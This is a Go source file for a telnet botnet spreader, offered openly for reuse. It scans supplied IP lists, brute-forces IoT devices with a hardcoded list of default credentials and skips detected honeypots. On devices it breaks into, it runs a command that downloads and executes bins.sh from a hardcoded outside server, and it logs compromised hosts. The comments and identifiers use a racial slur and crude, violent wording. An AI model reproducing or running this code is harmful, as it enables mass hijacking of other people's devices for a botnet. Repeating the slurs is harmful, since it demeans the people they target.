// ########## TELNET BOTNET BUILDER ##########
// made by expection – if you don't know how to use this, read setup.txt first
// feel free to skid the code, i don't give a shit
// ###########################################

package main

import (
	"bufio"
	"flag"
	"fmt"
	"net"
	"os"
	"regexp"
	"strings"
	"sync"
	syncatomic "sync/atomic"
	"time"
)

// ------------------------------------------------------------------
// CONFIG – change YOURIP to your real server (8.213.214.55)
// ------------------------------------------------------------------
const PAYLOAD_URL = "http://8.213.214.55:8080/bins.sh"
const CMD = "cd /tmp && (wget -q -O bins.sh " + PAYLOAD_URL + " || curl -k -s -o bins.sh " + PAYLOAD_URL + " || busybox wget -q -O bins.sh " + PAYLOAD_URL + "); chmod +x bins.sh 2>/dev/null; ./bins.sh &\n"
// list of default creds that actually work on iot garbage
var creds = [][2]string{
	{"root", ""}, {"root", "root"}, {"admin", "admin"}, {"user", "user"},
	{"root", "1234"}, {"admin", "1234"}, {"root", "default"}, {"admin", "password"},
	{"root", "123456"}, {"ubnt", "ubnt"}, {"root", "toor"}, {"root", "system"},
	{"admin", "admin123"}, {"root", "12345"}, {"root", "telnet"}, {"root", "vizxv"},
	{"root", "xc3511"}, {"root", "7ujMko0vizxv"}, {"root", "realtek"}, {"root", "anko"},
	{"root", "Zte521"}, {"root", "juantech"}, {"root", "xmhdipc"}, {"admin", "admin1234"},
	{"admin", ""}, {"support", "support"}, {"guest", "guest"}, {"root", "default123"},
	{"root", "123123"}, {"root", "123456789"}, {"user", "user"}, {"ftp", "ftp"},
	{"pi", "raspberry"}, {"root", "password"}, {"root", "12345"}, {"root", "pass"},
}

// ------------------------------------------------------------------
// shell prompt regexes – waits for $, #, >, %, or busybox style
// ------------------------------------------------------------------
var shellPrompts = []*regexp.Regexp{
	regexp.MustCompile(`\$ $`), regexp.MustCompile(`\$\\ $`),
	regexp.MustCompile(`# $`), regexp.MustCompile(`#\\ $`),
	regexp.MustCompile(`> $`), regexp.MustCompile(`>\\ $`),
	regexp.MustCompile(`% $`), regexp.MustCompile(`%\\ $`),
	regexp.MustCompile(`\(.*\)#`), regexp.MustCompile(`\(.*\)\$`),
}

// login prompt patterns – "login:" or "Username:"
var loginPrompts = []*regexp.Regexp{
	regexp.MustCompile(`login: $`), regexp.MustCompile(`Login: $`),
	regexp.MustCompile(`Username: $`), regexp.MustCompile(`username: $`),
}

// password prompt patterns
var passwordPrompts = []*regexp.Regexp{
	regexp.MustCompile(`Password: $`), regexp.MustCompile(`password: $`),
}

// strings that mean login failed
var loginFailPatterns = []*regexp.Regexp{
	regexp.MustCompile(`(?i)Login incorrect`), regexp.MustCompile(`(?i)Authentication failed`),
	regexp.MustCompile(`(?i)Access denied`), regexp.MustCompile(`(?i)Login failed`),
	regexp.MustCompile(`(?i)invalid login`), regexp.MustCompile(`(?i)bad password`),
	regexp.MustCompile(`(?i)Permission denied`), regexp.MustCompile(`(?i)incorrect password`),
}

// ------------------------------------------------------------------
// NIGGAPOT DETECTOR – shit that looks like a honeypot
// ------------------------------------------------------------------
var niggapotBanners = []*regexp.Regexp{
	regexp.MustCompile(`(?i)\bkippo\b`), regexp.MustCompile(`(?i)\bcowrie\b`),
	regexp.MustCompile(`(?i)\bdionaea\b`), regexp.MustCompile(`(?i)\bhonssh\b`),
	regexp.MustCompile(`(?i)\btelnet\.honey\b`), regexp.MustCompile(`(?i)\bhoneytrap\b`),
	regexp.MustCompile(`(?i)\bheralding\b`), regexp.MustCompile(`(?i)\bconpot\b`),
	regexp.MustCompile(`(?i)\btpotce\b`),
}

// ------------------------------------------------------------------
// global stats (atomic because of threads)
// ------------------------------------------------------------------
var (
	totalTasks int32
	scanned    int32
	hacked     int32
	openPorts  int32
	niggapots  int32
	failed     int32
	startTime  = time.Now()
	port       int
	threads    int
)

func main() {
	flag.IntVar(&port, "port", 23, "port to scan (23=telnet)")
	flag.IntVar(&threads, "threads", 500, "concurrent workers")
	flag.Parse()

	// if you're too dumb to read this, check setup.txt
	if _, err := os.Stat("setup.txt"); os.IsNotExist(err) {
		fmt.Fprintln(os.Stderr, "[!] setup.txt not found. read the damn instructions.")
		os.Exit(1)
	}

	ips := readIPs()
	total := len(ips)
	if total == 0 {
		fmt.Fprintln(os.Stderr, "no ips provided. pipe masscan output or cat ips.txt | ./exploit")
		os.Exit(1)
	}
	syncatomic.StoreInt32(&totalTasks, int32(total))

	fmt.Printf("[+] loaded %d targets, scanning port %d with %d threads\n", total, port, threads)
	fmt.Printf("[+] payload: %s\n", PAYLOAD_URL)
	fmt.Printf("[+] niggapot detection: %d banner patterns\n", len(niggapotBanners))
	fmt.Println("")

	go printStats()

	sem := make(chan struct{}, threads)
	var wg sync.WaitGroup

	for _, ip := range ips {
		wg.Add(1)
		go func(ip string) {
			defer wg.Done()
			sem <- struct{}{}
			defer func() { <-sem }()
			processIP(ip)
		}(ip)
	}

	wg.Wait()
	close(sem)

	elapsed := time.Since(startTime).Round(time.Second)
	fmt.Printf("\n\n[*] finished in %v\n", elapsed)
	fmt.Printf("    total:     %d\n", total)
	fmt.Printf("    scanned:   %d\n", syncatomic.LoadInt32(&scanned))
	fmt.Printf("    open:      %d\n", syncatomic.LoadInt32(&openPorts))
	fmt.Printf("    niggapots: %d\n", syncatomic.LoadInt32(&niggapots))
	fmt.Printf("    hacked:    %d\n", syncatomic.LoadInt32(&hacked))
	fmt.Printf("    failed:    %d\n", syncatomic.LoadInt32(&failed))
}

// prints realtime progress every second
func printStats() {
	ticker := time.NewTicker(1 * time.Second)
	defer ticker.Stop()
	for range ticker.C {
		s := syncatomic.LoadInt32(&scanned)
		t := syncatomic.LoadInt32(&totalTasks)
		o := syncatomic.LoadInt32(&openPorts)
		n := syncatomic.LoadInt32(&niggapots)
		succ := syncatomic.LoadInt32(&hacked)
		f := syncatomic.LoadInt32(&failed)
		elapsed := int(time.Since(startTime).Seconds())
		fmt.Printf("\r[%ds] %d/%d | open:%d niggapot:%d hacked:%d fail:%d", elapsed, s, t, o, n, succ, f)
	}
}

// reads IPs from stdin (one per line, ip or ip:port)
func readIPs() []string {
	scanner := bufio.NewScanner(os.Stdin)
	var ips []string
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		// strip optional port
		ip := strings.SplitN(line, ":", 2)[0]
		ips = append(ips, ip)
	}
	return ips
}

// main worker for one IP
func processIP(ip string) {
	syncatomic.AddInt32(&scanned, 1)
	if !isPortOpen(ip, port, 1*time.Second) {
		syncatomic.AddInt32(&failed, 1)
		return
	}
	syncatomic.AddInt32(&openPorts, 1)

	for _, cred := range creds {
		if tryLogin(ip, port, cred[0], cred[1]) {
			syncatomic.AddInt32(&hacked, 1)
			logSuccess(ip, cred[0], cred[1])
			return
		}
	}
	syncatomic.AddInt32(&failed, 1)
}

// check if TCP port is open
func isPortOpen(ip string, port int, timeout time.Duration) bool {
	conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", ip, port), timeout)
	if err != nil {
		return false
	}
	conn.Close()
	return true
}

// the whole login logic, waits for prompts, sends creds, checks for honeypot
func tryLogin(ip string, port int, user, pass string) bool {
	conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", ip, port), 5*time.Second)
	if err != nil {
		return false
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(12 * time.Second))

	// read the initial banner – often gives away a niggapot
	banner := readUntil(conn, 512, 2*time.Second)
	if isNiggapot(banner) {
		syncatomic.AddInt32(&niggapots, 1)
		return false
	}

	// wake up the session (some devices need this)
	conn.Write([]byte("\r\n"))

	// wait for login prompt
	if !waitForPrompt(conn, loginPrompts, 2*time.Second) {
		return false
	}
	conn.Write([]byte(user + "\r\n"))

	// wait for password prompt
	if !waitForPrompt(conn, passwordPrompts, 2*time.Second) {
		return false
	}
	conn.Write([]byte(pass + "\r\n"))

	// check if the device immediately says login failed
	if checkLoginFailure(conn) {
		return false
	}

	// wait for a shell prompt ($, #, >, etc.)
	if !waitForPrompt(conn, shellPrompts, 2*time.Second) {
		return false
	}

	// if we got here, we have a shell. deploy the payload.
	conn.Write([]byte(CMD))
	time.Sleep(200 * time.Millisecond)
	conn.Write([]byte("exit\r\n"))
	return true
}

// read at most 'max' bytes or until timeout
func readUntil(conn net.Conn, max int, timeout time.Duration) string {
	conn.SetReadDeadline(time.Now().Add(timeout))
	buf := make([]byte, max)
	n, err := conn.Read(buf)
	if err != nil {
		return ""
	}
	return string(buf[:n])
}

// wait for any of the given regexp patterns to appear in the data stream
func waitForPrompt(conn net.Conn, prompts []*regexp.Regexp, timeout time.Duration) bool {
	deadline := time.Now().Add(timeout)
	buf := make([]byte, 1024)
	accum := ""

	for time.Now().Before(deadline) {
		conn.SetReadDeadline(time.Now().Add(500 * time.Millisecond))
		n, err := conn.Read(buf)
		if err != nil {
			if netErr, ok := err.(net.Error); ok && netErr.Timeout() {
				continue
			}
			return false
		}
		accum += string(buf[:n])
		for _, re := range prompts {
			if re.FindStringIndex(accum) != nil {
				return true
			}
		}
	}
	return false
}

// see if the device sent an error message after we sent password
func checkLoginFailure(conn net.Conn) bool {
	buf := make([]byte, 1024)
	conn.SetReadDeadline(time.Now().Add(1 * time.Second))
	n, err := conn.Read(buf)
	if err != nil {
		return false
	}
	data := string(buf[:n])
	for _, re := range loginFailPatterns {
		if re.MatchString(data) {
			return true
		}
	}
	return false
}

// niggapot detector – checks banner for known honeypot strings
func isNiggapot(banner string) bool {
	for _, re := range niggapotBanners {
		if re.MatchString(banner) {
			return true
		}
	}
	return false
}

// write a successful compromise to raped.txt
func logSuccess(ip, user, pass string) {
	line := fmt.Sprintf("%s:%d %s:%s", ip, port, user, pass)
	fmt.Printf("\n[+] %s\n", line)
	f, err := os.OpenFile("raped.txt", os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0644)
	if err != nil {
		return
	}
	defer f.Close()
	f.WriteString(line + "\n")
}
